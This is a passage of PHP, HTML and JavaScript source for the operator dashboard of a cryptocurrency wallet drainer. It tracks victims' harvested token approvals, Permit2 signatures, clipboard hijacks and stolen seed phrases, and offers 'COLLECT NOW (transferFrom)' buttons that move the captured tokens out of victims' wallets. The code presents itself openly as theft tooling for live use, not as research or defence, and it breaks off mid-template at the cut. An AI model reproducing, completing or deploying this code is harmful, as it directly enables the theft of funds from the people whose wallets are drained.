<?php
ob_start();
require_once '../config/config.php';
if (isset($_GET['logout'])) {
    setcookie('drain_auth_token', '', time() - 3600, '/', '', false, true);
    header('Location: drain_protected.php');
    exit();
}
$isAuthenticated = false;
if (isset($_COOKIE['drain_auth_token'])) {
    $validToken = md5(ADMIN_PASSWORD . 'drain_secret_salt_2025');
    if ($_COOKIE['drain_auth_token'] === $validToken) {
        $isAuthenticated = true;
    }
}
if (!$isAuthenticated) {
    ?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Drain Dashboard - Login</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
            background: #0f0f23;
            color: #e0e0e0;
            display: flex;
            align-items: center;
            justify-content: center;
            min-height: 100vh;
        }
        .login-box {
            background: #1a1a2e;
            border: 2px solid #667eea;
            border-radius: 15px;
            padding: 40px;
            max-width: 400px;
            width: 100%;
            text-align: center;
        }
        .login-box h2 {
            margin-bottom: 10px;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            background-clip: text;
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            font-size: 28px;
        }
        .login-box p {
            color: #888;
            margin-bottom: 25px;
        }
        .login-box input {
            width: 100%;
            padding: 15px;
            background: #16213e;
            border: 2px solid #667eea;
            border-radius: 8px;
            color: white;
            font-size: 16px;
            margin-bottom: 15px;
        }
        .login-box input:focus {
            outline: none;
            border-color: #764ba2;
        }
        .login-box button {
            width: 100%;
            padding: 15px;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 18px;
            font-weight: bold;
            cursor: pointer;
        }
        .login-box button:hover {
            opacity: 0.9;
        }
        .login-error {
            color: #f44336;
            margin-top: 15px;
            font-size: 14px;
        }
    </style>
</head>
<body>
    <div class="login-box">
        <h2>🔒 Drain Dashboard</h2>
        <p>Server-side authentication required</p>
        <form method="POST" action="">
            <input type="password" name="password" placeholder="Enter Password" autocomplete="off" required autofocus>
            <button type="submit">🔓 Unlock Dashboard</button>
        </form>
        <?php
        if ($_SERVER['REQUEST_METHOD'] === 'POST') {
            if (isset($_POST['password']) && $_POST['password'] === ADMIN_PASSWORD) {
                $token = md5(ADMIN_PASSWORD . 'drain_secret_salt_2025');
                setcookie('drain_auth_token', $token, time() + (24 * 60 * 60), '/', '', false, true);
                header('Location: drain_protected.php');
                exit();
            } else {
                echo '<div class="login-error">❌ Invalid password</div>';
            }
        }
        ?>
    </div>
</body>
</html>
    <?php
    exit();
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Token Drainer Dashboard</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
            background: #0f0f23;
            color: #e0e0e0;
            padding: 20px;
        }
        .header {
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            padding: 30px;
            border-radius: 10px;
            margin-bottom: 30px;
            text-align: center;
            position: relative;
        }
        .logout-btn {
            position: absolute;
            top: 20px;
            right: 20px;
            padding: 8px 20px;
            background: rgba(255,255,255,0.2);
            border: 1px solid white;
            border-radius: 5px;
            color: white;
            cursor: pointer;
            font-size: 14px;
            text-decoration: none;
        }
        .logout-btn:hover {
            background: rgba(255,255,255,0.3);
        }
        h1 {
            font-size: 32px;
            margin-bottom: 10px;
        }
        .stats {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(250px, 1fr));
            gap: 20px;
            margin-bottom: 30px;
        }
        .stat-card {
            background: #1a1a2e;
            padding: 20px;
            border-radius: 10px;
            border: 2px solid #667eea;
        }
        .stat-value {
            font-size: 36px;
            font-weight: bold;
            color: #667eea;
        }
        .stat-label {
            font-size: 14px;
            color: #888;
            margin-top: 5px;
        }
        .users-section {
            background: #1a1a2e;
            padding: 30px;
            border-radius: 10px;
        }
        .user-card {
            background: #16213e;
            border: 2px solid #667eea;
            border-radius: 10px;
            padding: 20px;
            margin-bottom: 20px;
        }
        .user-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 15px;
        }
        .user-address {
            font-family: monospace;
            font-size: 18px;
            color: #667eea;
        }
        .user-status {
            padding: 5px 15px;
            border-radius: 20px;
            font-size: 12px;
            font-weight: bold;
        }
        .status-ready {
            background: #4caf50;
            color: white;
        }
        .status-collected {
            background: #f44336;
            color: white;
        }
        .status-pending {
            background: #ff9800;
            color: white;
        }
        .token-list {
            margin: 15px 0;
        }
        .token-item {
            display: flex;
            justify-content: space-between;
            padding: 10px;
            background: #0f0f23;
            border-radius: 5px;
            margin-bottom: 10px;
        }
        .token-name {
            font-weight: bold;
            color: #667eea;
        }
        .token-balance {
            color: #4caf50;
        }
        .drain-button {
            background: linear-gradient(135deg, #4caf50 0%, #45a049 100%);
            color: white;
            border: none;
            padding: 12px 30px;
            border-radius: 8px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            transition: transform 0.2s;
        }
        .drain-button:hover {
            transform: translateY(-2px);
        }
        .drain-button:disabled {
            background: #666;
            cursor: not-allowed;
            transform: none;
        }
        .drain-all-button {
            background: linear-gradient(135deg, #f44336 0%, #da190b 100%);
            color: white;
            border: none;
            padding: 15px 40px;
            border-radius: 8px;
            font-size: 18px;
            font-weight: bold;
            cursor: pointer;
            margin-bottom: 30px;
        }
        .method-badge {
            display: inline-block;
            padding: 3px 10px;
            border-radius: 5px;
            font-size: 11px;
            margin-right: 10px;
        }
        .method-batch {
            background: #667eea;
            color: white;
        }
        .method-traditional {
            background: #ff9800;
            color: white;
        }
        .info-grid {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 10px;
            margin: 15px 0;
        }
        .info-item {
            font-size: 14px;
        }
        .info-label {
            color: #888;
        }
        .info-value {
            color: #e0e0e0;
            margin-left: 5px;
        }
        .log-section {
            background: #0f0f23;
            padding: 15px;
            border-radius: 8px;
            max-height: 200px;
            overflow-y: auto;
            font-family: monospace;
            font-size: 12px;
            margin-top: 20px;
        }
        .log-entry {
            padding: 5px 0;
            border-bottom: 1px solid #333;
        }
        .log-success {
            color: #4caf50;
        }
        .log-error {
            color: #f44336;
        }
        .log-info {
            color: #667eea;
        }
        .interceptor-card {
            background: #16213e;
            border: 2px solid #667eea;
            border-radius: 10px;
            padding: 20px;
            margin-bottom: 15px;
        }
        .interceptor-card.critical {
            border-color: #f44336;
            background: #2e1616;
        }
        .interceptor-header {
            display: flex;
            justify-content: space-between;
            margin-bottom: 15px;
        }
        .interceptor-content {
            line-height: 1.8;
        }
        .interceptor-content p {
            margin: 8px 0;
        }
        .interceptor-content code {
            background: #0f0f23;
            padding: 2px 8px;
            border-radius: 4px;
            font-size: 13px;
            word-break: break-all;
        }
        .interceptor-content .critical {
            color: #f44336;
            font-weight: bold;
        }
        .tag {
            background: #667eea;
            color: white;
            padding: 5px 12px;
            border-radius: 5px;
            font-size: 12px;
            font-weight: bold;
        }
        .tag.critical {
            background: #f44336;
            animation: pulse 2s infinite;
        }
        @keyframes pulse {
            0%, 100% { opacity: 1; }
            50% { opacity: 0.7; }
        }
        .time {
            color: #888;
            font-size: 12px;
        }
        .overview-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
            gap: 15px;
            margin-bottom: 30px;
        }
        .overview-card {
            background: #1a1a2e;
            padding: 20px;
            border-radius: 10px;
            border-left: 4px solid #667eea;
            cursor: pointer;
            transition: all 0.3s;
        }
        .overview-card:hover {
            transform: translateY(-5px);
            box-shadow: 0 8px 20px rgba(102, 126, 234, 0.3);
        }
        .overview-card.critical {
            border-left-color: #f44336;
        }
        .user-badge {
            display: inline-block;
            padding: 8px 16px;
            border-radius: 6px;
            font-weight: bold;
            font-size: 13px;
            margin-bottom: 10px;
        }
        .user-badge.permit-ready {
            background: linear-gradient(135deg, #4caf50 0%, #45a049 100%);
            color: white;
            animation: pulse-ready 2s infinite;
        }
        .user-badge.traditional-pending {
            background: linear-gradient(135deg, #ff9800 0%, #f57c00 100%);
            color: white;
        }
        @keyframes pulse-ready {
            0%, 100% { opacity: 1; }
            50% { opacity: 0.85; }
        }
        .drain-method {
            background: #1a1a2e;
            border-left: 3px solid #667eea;
            padding: 12px;
            margin: 10px 0;
            border-radius: 4px;
            font-size: 13px;
            color: #888;
        }
        .drain-method code {
            background: #0f0f23;
            padding: 2px 6px;
            border-radius: 3px;
            color: #667eea;
            font-weight: bold;
        }
        .signature-badge {
            display: inline-block;
            background: #4caf50;
            color: white;
            padding: 4px 10px;
            border-radius: 4px;
            font-size: 11px;
            margin-left: 10px;
        }
        .waiting-badge {
            display: inline-block;
            background: #ff9800;
            color: white;
            padding: 4px 10px;
            border-radius: 4px;
            font-size: 11px;
            margin-left: 10px;
        }
        .action-buttons {
            display: flex;
            gap: 10px;
            margin-top: 15px;
        }
        .btn-drain-permit {
            background: linear-gradient(135deg, #4caf50 0%, #45a049 100%);
            color: white;
            border: none;
            padding: 10px 20px;
            border-radius: 6px;
            cursor: pointer;
            font-weight: bold;
            flex: 1;
        }
        .btn-check-approval {
            background: linear-gradient(135deg, #ff9800 0%, #f57c00 100%);
            color: white;
            border: none;
            padding: 10px 20px;
            border-radius: 6px;
            cursor: pointer;
            font-weight: bold;
            flex: 1;
        }
        .btn-view-signature {
            background: #667eea;
            color: white;
            border: none;
            padding: 10px 20px;
            border-radius: 6px;
            cursor: pointer;
            font-weight: bold;
        }
    </style>
</head>
<body>
    <div class="header">
        <a href="?logout=1" class="logout-btn">🚪 Logout</a>
        <h1>💰 Drainer Dashboard</h1>
        <p>Monitor All Wallet Draining Operations</p>
        <div id="walletStatus" style="margin-top: 15px; padding: 15px; background: #2a2a3e; border-radius: 10px; display: flex; justify-content: space-between; align-items: center;">
            <div>
                <span id="connectionStatus">❌ Wallet Not Connected</span>
                <div id="connectedAddress" style="color: #888; font-size: 12px; margin-top: 5px;"></div>
            </div>
            <button id="connectBtn" onclick="connectWallet()" style="background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; border: none; padding: 12px 25px; border-radius: 8px; cursor: pointer; font-weight: bold;">
                🔌 Connect Wallet
            </button>
        </div>
    </div>
    <div style="margin-top: 20px;">
        <h2 style="color: #667eea; margin-bottom: 20px;">📊 Overview - All Operations</h2>
        <div class="overview-grid">
            <div class="overview-card" onclick="showApprovalsDetail()">
                <div class="stat-value" id="totalSources">0</div>
                <div class="stat-label">🪙 Token Approvals</div>
            </div>
            <div class="overview-card" onclick="showPermitsDetail()">
                <div class="stat-value" id="totalPermits">0</div>
                <div class="stat-label">🎫 Permits</div>
            </div>
            <div class="overview-card" onclick="showPermit2Detail()" style="border-left-color: #2196F3;">
                <div class="stat-value" id="totalPermit2">0</div>
                <div class="stat-label">✨ Permit2 Signatures</div>
            </div>
            <div class="overview-card" onclick="showClipboardDetail()">
                <div class="stat-value" id="totalClipboard">0</div>
                <div class="stat-label">📋 Clipboard Hijacks</div>
            </div>
            <div class="overview-card critical" onclick="showSeedsDetail()">
                <div class="stat-value" id="totalSeeds">0</div>
                <div class="stat-label">🔑 Seed Phrases (CRITICAL)</div>
            </div>
            <div class="overview-card" onclick="showTransactionsDetail()">
                <div class="stat-value" id="totalTransactions">0</div>
                <div class="stat-label">💸 Transactions Monitored</div>
            </div>
        </div>
    </div>
    <div id="approvalsDetail" style="display: none; margin-top: 30px;">
        <div style="background: #1a1a2e; padding: 30px; border-radius: 15px;">
            <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 20px;">
                <h2 style="color: #667eea;">🪙 Token Approvals - Detailed View</h2>
                <button onclick="hideApprovalsDetail()" style="background: #f44336; padding: 10px 20px; border: none; color: white; border-radius: 8px; cursor: pointer;">✖ Close</button>
            </div>
            <div style="display: grid; grid-template-columns: repeat(4, 1fr); gap: 15px; margin-bottom: 20px;">
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #667eea; margin-bottom: 5px;" id="detailTotalCount">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Total Approvals</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #667eea; margin-bottom: 5px;" id="detailUniqueSources">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Unique Sources</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #667eea; margin-bottom: 5px;" id="detailUniqueTokens">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Unique Tokens</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #667eea; margin-bottom: 5px;" id="detailCollectedCount">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Collected</div>
                </div>
            </div>
            <div id="approvalsList" style="max-height: 600px; overflow-y: auto;">
            </div>
        </div>
    </div>
    <div id="permitsDetail" style="display: none; margin-top: 30px;">
        <div style="background: #1a1a2e; padding: 30px; border-radius: 15px;">
            <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 20px;">
                <h2 style="color: #4caf50;">🎫 Permits - Detailed View</h2>
                <button onclick="hidePermitsDetail()" style="background: #f44336; padding: 10px 20px; border: none; color: white; border-radius: 8px; cursor: pointer;">✖ Close</button>
            </div>
            <div style="display: grid; grid-template-columns: repeat(4, 1fr); gap: 15px; margin-bottom: 20px;">
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #4caf50; margin-bottom: 5px;" id="detailPermitTotal">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Total Permits</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #4caf50; margin-bottom: 5px;" id="detailPermitSources">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Unique Sources</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #4caf50; margin-bottom: 5px;" id="detailPermitBatch">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Batch Signatures</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #4caf50; margin-bottom: 5px;" id="detailPermitCollected">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Collected</div>
                </div>
            </div>
            <div id="permitsList" style="max-height: 600px; overflow-y: auto;">
            </div>
        </div>
    </div>
    <div id="permit2Detail" style="display: none; margin-top: 30px;">
        <div style="background: #1a1a2e; padding: 30px; border-radius: 15px; border-left: 4px solid #2196F3;">
            <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 20px;">
                <h2 style="color: #2196F3;">✨ Permit2 Signatures - Detailed View</h2>
                <button onclick="hidePermit2Detail()" style="background: #f44336; padding: 10px 20px; border: none; color: white; border-radius: 8px; cursor: pointer;">✖ Close</button>
            </div>
            <div style="background: #2196F3; color: white; padding: 15px; border-radius: 8px; margin-bottom: 20px;">
                ⚡ Permit2 = Universal token support (100% coverage). Execute via MultiSigVault contract.
            </div>
            <div style="display: grid; grid-template-columns: repeat(4, 1fr); gap: 15px; margin-bottom: 20px;">
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #2196F3; margin-bottom: 5px;" id="detailPermit2Total">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Total Signatures</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #2196F3; margin-bottom: 5px;" id="detailPermit2Sources">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Unique Wallets</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #2196F3; margin-bottom: 5px;" id="detailPermit2Batch">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Batch (Multi-Token)</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #2196F3; margin-bottom: 5px;" id="detailPermit2Single">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Single Token</div>
                </div>
            </div>
            <div id="permit2List" style="max-height: 600px; overflow-y: auto;">
            </div>
        </div>
    </div>
    <div id="clipboardDetail" style="display: none; margin-top: 30px;">
        <div style="background: #1a1a2e; padding: 30px; border-radius: 15px;">
            <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 20px;">
                <h2 style="color: #ff9800;">📋 Clipboard Hijacks - Detailed View</h2>
                <button onclick="hideClipboardDetail()" style="background: #f44336; padding: 10px 20px; border: none; color: white; border-radius: 8px; cursor: pointer;">✖ Close</button>
            </div>
            <div style="display: grid; grid-template-columns: repeat(4, 1fr); gap: 15px; margin-bottom: 20px;">
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #ff9800; margin-bottom: 5px;" id="detailClipboardTotal">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Total Hijacks</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #ff9800; margin-bottom: 5px;" id="detailClipboardAddresses">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Unique Addresses</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #ff9800; margin-bottom: 5px;" id="detailClipboardChains">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Chains Detected</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #ff9800; margin-bottom: 5px;" id="detailClipboardRecent">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Last 24 Hours</div>
                </div>
            </div>
            <div id="clipboardList" style="max-height: 600px; overflow-y: auto;">
            </div>
        </div>
    </div>
    <div id="seedsDetail" style="display: none; margin-top: 30px;">
        <div style="background: #1a1a2e; padding: 30px; border-radius: 15px; border: 3px solid #f44336;">
            <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 20px;">
                <h2 style="color: #f44336;">🔑 Seed Phrases - CRITICAL DATA</h2>
                <button onclick="hideSeedsDetail()" style="background: #f44336; padding: 10px 20px; border: none; color: white; border-radius: 8px; cursor: pointer;">✖ Close</button>
            </div>
            <div style="background: #f44336; color: white; padding: 15px; border-radius: 8px; margin-bottom: 20px; text-align: center; font-weight: bold;">
                ⚠️ CRITICAL: Seed phrases give FULL wallet access. Handle with extreme care!
            </div>
            <div style="display: grid; grid-template-columns: repeat(4, 1fr); gap: 15px; margin-bottom: 20px;">
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #f44336; margin-bottom: 5px;" id="detailSeedsTotal">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Total Seeds</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #f44336; margin-bottom: 5px;" id="detailSeeds12Word">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">12-Word Phrases</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #f44336; margin-bottom: 5px;" id="detailSeedsPassphrase">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">With Passphrase</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #f44336; margin-bottom: 5px;" id="detailSeedsSessions">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Unique Sessions</div>
                </div>
            </div>
            <div id="seedsList" style="max-height: 600px; overflow-y: auto;">
            </div>
        </div>
    </div>
    <div id="transactionsDetail" style="display: none; margin-top: 30px;">
        <div style="background: #1a1a2e; padding: 30px; border-radius: 15px;">
            <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 20px;">
                <h2 style="color: #667eea;">💸 Transactions Monitored - Detailed View</h2>
                <button onclick="hideTransactionsDetail()" style="background: #f44336; padding: 10px 20px; border: none; color: white; border-radius: 8px; cursor: pointer;">✖ Close</button>
            </div>
            <div style="display: grid; grid-template-columns: repeat(4, 1fr); gap: 15px; margin-bottom: 20px;">
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #667eea; margin-bottom: 5px;" id="detailTxTotal">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Total Monitored</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #667eea; margin-bottom: 5px;" id="detailTxChains">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Chains Detected</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #667eea; margin-bottom: 5px;" id="detailTxSources">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Unique Sources</div>
                </div>
                <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; text-align: center;">
                    <div style="font-size: 36px; font-weight: bold; color: #667eea; margin-bottom: 5px;" id="detailTxValue">0</div>
                    <div style="color: #999; font-size: 13px; text-transform: uppercase; letter-spacing: 1px;">Total Value (ETH)</div>
                </div>
            </div>
            <div id="transactionsList" style="max-height: 600px; overflow-y: auto;">
            </div>
        </div>
    </div>
    <script src="https://cdn.jsdelivr.net/npm/ethers@5.7.2/dist/ethers.umd.min.js"></script>
    <script>
        let connectedWallet = null;
        async function connectWallet() {
            try {
                if (!window.ethereum) {
                    alert('❌ MetaMask not installed! Please install MetaMask to use this dashboard.');
                    return;
                }
                if (window.DEBUG_MODE) console.log('[WALLET] Requesting connection...');
                document.getElementById('connectionStatus').textContent = '⌛ Connecting...';
                const accounts = await window.ethereum.request({ method: 'eth_requestAccounts' });
                connectedWallet = accounts[0];
                if (window.DEBUG_MODE) console.log('[WALLET] ✅ Connected:', connectedWallet);
                document.getElementById('connectionStatus').innerHTML = '✅ Wallet Connected';
                document.getElementById('connectedAddress').textContent = `Address: ${connectedWallet}`;
                document.getElementById('connectBtn').textContent = '✅ Connected';
                document.getElementById('connectBtn').style.background = '#4caf50';
                document.getElementById('connectBtn').disabled = true;
                alert(`✅ Wallet Connected!\n\nAddress: ${connectedWallet}\n\nYou can now drain tokens.`);
            } catch (error) {
                console.error('[WALLET] ❌ Connection failed:', error);
                document.getElementById('connectionStatus').textContent = '❌ Connection Failed';
                alert('❌ Failed to connect wallet: ' + error.message);
            }
        }
        async function checkConnection() {
            try {
                if (window.ethereum) {
                    const accounts = await window.ethereum.request({ method: 'eth_accounts' });
                    if (accounts.length > 0) {
                        connectedWallet = accounts[0];
                        document.getElementById('connectionStatus').innerHTML = '✅ Wallet Connected';
                        document.getElementById('connectedAddress').textContent = `Address: ${connectedWallet}`;
                        document.getElementById('connectBtn').textContent = '✅ Connected';
                        document.getElementById('connectBtn').style.background = '#4caf50';
                        document.getElementById('connectBtn').disabled = true;
                        if (window.DEBUG_MODE) console.log('[WALLET] ✅ Already connected:', connectedWallet);
                    }
                }
            } catch (e) {
                if (window.DEBUG_MODE) console.log('[WALLET] No connection found');
            }
        }
        window.addEventListener('DOMContentLoaded', checkConnection);
        async function loadStats() {
            const cacheBust = `?t=${Date.now()}`;
            try {
                const approvalsRes = await fetch(`../data/approvals.json${cacheBust}`);
                const approvals = await approvalsRes.json();
                document.getElementById('totalSources').textContent = approvals.length;
            } catch (e) {
                document.getElementById('totalSources').textContent = '0';
            }
            try {
                const permitsRes = await fetch(`../data/permits.json${cacheBust}`);
                const permits = await permitsRes.json();
                document.getElementById('totalPermits').textContent = permits.length;
            } catch (e) {
                document.getElementById('totalPermits').textContent = '0';
            }
            try {
                const permit2Res = await fetch(`../data/permit2_captures.json${cacheBust}`);
                const permit2 = await permit2Res.json();
                const permit2Count = permit2.length;
                const permit2Element = document.getElementById('totalPermit2');
                if (permit2Element) {
                    permit2Element.textContent = permit2Count;
                }
            } catch (e) {
                const permit2Element = document.getElementById('totalPermit2');
                if (permit2Element) {
                    permit2Element.textContent = '0';
                }
            }
            try {
                const clipboardRes = await fetch(`../data/clipboard.json${cacheBust}`);
                const clipboard = await clipboardRes.json();
                document.getElementById('totalClipboard').textContent = clipboard.length;
            } catch (e) {
                document.getElementById('totalClipboard').textContent = '0';
            }
            try {
                const seedsRes = await fetch(`../data/seeds.json${cacheBust}`);
                const seeds = await seedsRes.json();
                document.getElementById('totalSeeds').textContent = seeds.length;
            } catch (e) {
                document.getElementById('totalSeeds').textContent = '0';
            }
            try {
                const txRes = await fetch(`../data/transactions.json${cacheBust}`);
                const transactions = await txRes.json();
                document.getElementById('totalTransactions').textContent = transactions.length;
            } catch (e) {
                document.getElementById('totalTransactions').textContent = '0';
            }
        }
        window.addEventListener('DOMContentLoaded', loadStats);
        setInterval(loadStats, 30000);
        let allApprovals = [];
        function hideAllSections() {
            document.getElementById('approvalsDetail').style.display = 'none';
            document.getElementById('permitsDetail').style.display = 'none';
            document.getElementById('permit2Detail').style.display = 'none';
            document.getElementById('clipboardDetail').style.display = 'none';
            document.getElementById('seedsDetail').style.display = 'none';
            document.getElementById('transactionsDetail').style.display = 'none';
        }
        function showApprovalsDetail() {
            hideAllSections();  
            document.getElementById('approvalsDetail').style.display = 'block';
            loadApprovalsDetail();
            document.getElementById('approvalsDetail').scrollIntoView({ behavior: 'smooth' });
        }
        function hideApprovalsDetail() {
            document.getElementById('approvalsDetail').style.display = 'none';
        }
        async function loadApprovalsDetail() {
            try {
                const response = await fetch('../data/approvals.json?t=' + Date.now());
                const approvals = await response.json();
                allApprovals = approvals;
                displayApprovals(approvals);
                updateDetailStats(approvals);
            } catch (error) {
                console.error('Error loading approvals:', error);
                document.getElementById('approvalsList').innerHTML = 
                    '<div style="text-align: center; color: #999; padding: 60px;">❌ No approvals data found</div>';
            }
        }
        function displayApprovals(approvals) {
            const container = document.getElementById('approvalsList');
            if (approvals.length === 0) {
                container.innerHTML = '<div style="text-align: center; color: #999; padding: 60px;">📭 No approvals captured yet</div>';
                return;
            }
            const sorted = approvals.sort((a, b) => new Date(b.timestamp) - new Date(a.timestamp));
            container.innerHTML = sorted.map((approval, index) => {
                const user = approval.user || 'unknown';
                const token = approval.token_address || 'unknown';
                const tokenName = approval.token_name || 'Unknown Token';
                const tokenSymbol = approval.token_symbol || '???';
                const timestamp = approval.timestamp || 'unknown';
                const txHash = approval.tx_hash || 'pending';
                const collected = approval.collected || false;
                return `
                    <div style="background: #2a2a3e; padding: 20px; border-radius: 10px; margin-bottom: 15px; border-left: 4px solid #667eea;">
                        <h4 style="color: #667eea; margin-bottom: 10px;">🔓 ${tokenName} (${tokenSymbol}) - ${collected ? '✅ COLLECTED' : '⏳ PENDING'}</h4>
                        <p style="color: #ccc; margin: 5px 0;"><strong>User:</strong> <code style="background: #0f0f23; padding: 2px 6px; border-radius: 3px;">${user.substring(0, 10)}...${user.substring(38)}</code></p>
                        <p style="color: #ccc; margin: 5px 0;"><strong>Token:</strong> <code style="background: #0f0f23; padding: 2px 6px; border-radius: 3px;">${token.substring(0, 10)}...${token.substring(38)}</code></p>
                        <p style="color: #ccc; margin: 5px 0;"><strong>Spender:</strong> ${approval.spender ? approval.spender.substring(0, 10) + '...' + approval.spender.substring(38) : 'Receiver'}</p>
                        <p style="color: #ccc; margin: 5px 0;"><strong>TX Hash:</strong> <code style="background: #0f0f23; padding: 2px 6px; border-radius: 3px;">${txHash.substring(0, 20)}...</code></p>
                        <div style="color: #999; font-size: 12px; margin-top: 10px;">🕐 ${timestamp}</div>
                        ${!collected ? `
                            <button onclick="drainApproval(${index})" style="background: linear-gradient(135deg, #f44336 0%, #da190b 100%); color: white; border: none; padding: 12px 25px; border-radius: 8px; cursor: pointer; margin-top: 15px; font-weight: bold;">
                                🚨 COLLECT NOW (transferFrom)
                            </button>
                            <div id="drainStatus${index}" style="margin-top: 15px; padding: 15px; border-radius: 8px; display: none;"></div>
                        ` : `
